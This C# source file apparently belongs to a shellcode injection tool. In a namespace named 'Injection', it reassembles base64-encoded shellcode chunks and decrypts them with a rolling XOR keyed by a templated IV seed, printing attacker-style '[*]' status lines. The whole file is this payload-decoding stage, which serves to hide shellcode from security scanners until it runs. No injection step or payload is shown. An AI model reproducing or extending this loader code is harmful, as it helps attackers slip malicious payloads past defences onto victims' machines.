using System.Collections;
using System.Collections.Generic;
using System;
using System.Linq;

namespace Injection {

    class CustomDecoder {
        public static string defaultSeed = "{ivSeed}";

        public static byte[] ParseSeed(string seed)
        {
            return ConvertFromHexString(seed);
        }

        public static byte[] ConvertFromHexString(string hex)
        {
            hex = hex.Replace(" ", "").Replace("0x", "");
            return Enumerable.Range(0, hex.Length / 2)
                             .Select(x => Convert.ToByte(hex.Substring(x * 2, 2), 16))
                             .ToArray();
        }

        public static byte[] StreamDecodePayload(List<string> shellcodeChunks, byte[] ivSeed)
        {
            int totalBytes = 0;
            foreach (string chunk in shellcodeChunks)
            {
                totalBytes += Convert.FromBase64String(chunk).Length;
            }
            byte [] shellcode = new byte[totalBytes];
            int offset = 0;

            foreach (string chunk in shellcodeChunks)
            {
                byte[] chunkBytes = Convert.FromBase64String(chunk);
                Buffer.BlockCopy(chunkBytes, 0, shellcode, offset, chunkBytes.Length);
                offset += chunkBytes.Length;
            }
            return DecryptRollingXORMultiSeed(shellcode, ivSeed);
        }
        public static byte[] DecryptRollingXORMultiSeed<T, U>(T shellcode, U ivSeed)
        {
            Console.WriteLine($"[*] Decrypting payload with generic types T: {typeof(T).Name}, U: {typeof(U).Name}");
            return DecryptRollingXORMultiSeed((dynamic)shellcode, (dynamic)ivSeed);
        }

        public static byte[] DecryptRollingXORMultiSeed(byte[] shellcode, string ivSeed)
        {
            return DecryptRollingXORMultiSeed(shellcode, ParseSeed(ivSeed));
        }
        public static byte[] DecryptRollingXORMultiSeed(List<string> shellcodeChunks, byte[] ivSeed)
        {
            Console.WriteLine($"[*] Decrypting payload with {shellcodeChunks.Count} chunks and IV seed length: {ivSeed.Length} bytes.");
            return DecryptRollingXORMultiSeed(Convert.FromBase64String(string.Join("", shellcodeChunks)), ivSeed);
        }
        public static byte[] DecryptRollingXORMultiSeed(string shellcode, byte[] ivSeed)
        {
            Console.WriteLine($"[*] Decrypting payload with shellcode length: {shellcode.Length} bytes and IV seed length: {ivSeed.Length} bytes.");
            return DecryptRollingXORMultiSeed(Convert.FromBase64String(shellcode), ivSeed);
        }
        public static byte[] DecryptRollingXORMultiSeed(byte[] encryptedShellcode, byte [] ivSeed )
        {
            for (int i = encryptedShellcode.Length - 1; i >= 0; i--)
            {
                if (i >= ivSeed.Length)
                {
                    encryptedShellcode[i] ^= encryptedShellcode[i - ivSeed.Length];
                }
                else
                {
                    encryptedShellcode[i] ^= ivSeed[i];
                }
            }
            return encryptedShellcode;
        }      

    }
}